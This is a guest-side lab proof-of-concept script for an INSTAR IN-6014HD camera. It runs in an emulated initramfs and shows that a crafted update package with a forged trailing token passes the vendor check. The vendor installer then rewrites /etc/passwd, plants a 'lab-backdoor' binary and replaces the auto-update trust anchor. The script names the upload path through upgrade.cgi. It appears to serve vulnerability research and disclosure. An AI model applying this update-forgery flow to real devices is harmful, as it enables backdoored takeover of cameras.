#!/bin/sh
# Guest-side PoC for INSTAR IN-6014HD (B05-19).  Runs as PID 1 (rdinit=/init) in a RAM-only initramfs built
# from the vendor /mnt/mtd update tree + Debian armel busybox/glibc.
#   labmode=poc : no network; call the vendor token check through an entry-point stub, then run the vendor
#                 installer on the crafted package.
#   labmode=web : start the vendor ipc_server with a lab-hook copy (HI_Media_Init returns 0) so that the
#                 vendor HTTP server listens on 192.168.0.158:80; the host uploads through upgrade.cgi.
export PATH=/bin:/sbin:/usr/bin:/usr/sbin
/bin/busybox mount -t devtmpfs devtmpfs /dev
exec </dev/ttyAMA0 >/dev/ttyAMA0 2>&1
/bin/busybox --install -s /bin
mount -t proc proc /proc
mount -t sysfs sysfs /sys
stty -echo
ulimit -c 0
hostname INSTAR-LAB
uname -a
echo "[lab] guest mode $labmode; uid=$(id -u)"
if [ "$labmode" = web ]; then
  for mod in failover net_failover virtio_mmio virtio_net; do insmod /lib/modules/$mod.ko 2>/dev/null; done
  ifconfig lo up
  ifconfig eth0 192.168.0.158 netmask 255.255.255.0 up
fi
# ipc_server NEEDs libiconv_plug.so, which the package does not ship; glibc exports the iconv* family
ln -s libc.so.6 /lib/libiconv_plug.so
cd /mnt/mtd/ipc
ls -l /mnt/mtd/ipc/upgrade /mnt/mtd/ipc/allexit.sh /etc/passwd
trust() {                                   # trust anchor + credentials of the auto-update client
  echo "[lab] $1: auto-update trust anchor and client configuration"
  sha256sum /mnt/mtd/ipc/cert/autoupdate.crt /mnt/mtd/ipc/update/config | sed 's#  /mnt/mtd/ipc/#  #'
  grep -E '^(host_address|user|pass)' /mnt/mtd/ipc/update/config \
    | sed '/^pass/ { /replaced-by-forged-package/! s/=.*/= <redacted: vendor value, see update\/config>/ }'
  head -2 /mnt/mtd/ipc/cert/autoupdate.crt | tail -1
}
trust before
case "$labmode" in
  poc)
    echo "[lab] ---- 1. vendor token check: verify(type=0x1002, token) called through the entry-point stub ----"
    for t in vendor forged badflag; do
      /lab/ipc_server.vfy.$t
      echo "[lab] ipc_server.vfy.$t -> exit=$?"
    done

    echo "[lab] ---- 2. stage the crafted package where upgrade.cgi stores it, then run the vendor installer ----"
    touch /mnt/mtd/ipc/update.flag0                        # Web UI first calls param.cgi?cmd=insu&-arg=873284
    cp /lab/poc_update.pkg /mnt/mtd/ipc/tmpfs/upgrade.zip  # upload type 0x1002 is saved here
    ls -l /mnt/mtd/ipc/tmpfs/upgrade.zip
    tail -c 128 /mnt/mtd/ipc/tmpfs/upgrade.zip > /tmp/tail.bin
    cmp /tmp/tail.bin /lab/token.forged && echo "[lab] last 128 bytes of the staged package == forged token"
    echo "[lab] before install: /etc/passwd and /mnt/mtd/ipc/lab-backdoor"
    cat /etc/passwd
    ls -l /mnt/mtd/ipc/lab-backdoor 2>&1
    sha256sum /mnt/mtd/ipc/upgrade
    echo "[lab] ipc_server worker thread (0x2962c): cp -f /mnt/mtd/ipc/upgrade tmpfs/upgrade; system(tmpfs/upgrade)"
    cp -f /mnt/mtd/ipc/upgrade /mnt/mtd/ipc/tmpfs/upgrade
    sha256sum /mnt/mtd/ipc/tmpfs/upgrade
    /mnt/mtd/ipc/tmpfs/upgrade
    echo "[lab] upgrade -> exit=$?"

    echo "[lab] after install: files written from the crafted package"
    cat /etc/passwd
    ls -l /mnt/mtd/ipc/lab-backdoor /mnt/mtd/ipc/web/web.ini
    /mnt/mtd/ipc/lab-backdoor
    trust after
    ;;
  web)
    echo "[lab] vendor ipc_server (lab-hook copy: HI_Media_Init returns 0), default configuration"
    cp -f conf.new/*.ini conf/
    mv conf.new/afterUpdate /lab/afterUpdate
    sed -i '/^dhcp[[:space:]]/s/"y/"n/' conf/config_net.ini
    printf '[network]\nmacaddr = "%s"\n' "$(cat /sys/class/net/eth0/address)" >conf/config_priv.ini
    mkdir -p /dev/pts
    mount -t devpts devpts /dev/pts
    ln -sf /dev/ptmx /dev/rs485
    for i in 0 1 2 3; do ln -sf /dev/ptmx /dev/ttyS$i; done
    ln -sf /dev/null /dev/infrared                        # absent IR LED device: open() must succeed
    mkdir -p tmpfs/sd
    ln -s /mnt/mtd/ipc/tmpfs/sd web/sd
    ln -s /mnt/mtd/ipc/tmpfs web/tmpfs
    touch tmpfs/initTime
    export TZ=UTC
    cp /lab/ipc_server.web tmpfs/ipc_server                  # same path and process name as the vendor run script
    sha256sum tmpfs/ipc_server
    ( ./tmpfs/ipc_server >/tmp/ipc.log 2>&1; echo "[lab] ipc_server exit=$?" ) &
    i=0
    while [ $i -lt 40 ]; do
      if netstat -lnt 2>/dev/null | grep -q ':80 '; then break; fi
      sleep 1; i=$((i+1))
    done
    echo "[lab] web ready: TCP port 80 listening after ${i}s"
    netstat -lnt
    if ! netstat -lnt 2>/dev/null | grep -q ':80 '; then
      echo "[lab] web not listening; last vendor messages:"; tail -25 /tmp/ipc.log
    fi
    if netstat -lnt 2>/dev/null | grep -q ':80 '; then
      echo "[lab] waiting 60 s for the host upload and the installer"
      sleep 60
    fi
    echo "[lab] vendor ipc_server output (stdout/stderr):"
    cat /tmp/ipc.log
    echo "[lab] guest state after the upload:"
    ls -l tmpfs/
    echo "[lab] /etc/passwd:"
    cat /etc/passwd
    ls -l /mnt/mtd/ipc/lab-backdoor 2>&1
    /mnt/mtd/ipc/lab-backdoor
    trust after
    ;;
esac
echo "[lab] poc done"
sync
poweroff -f
sleep 5
reboot -f
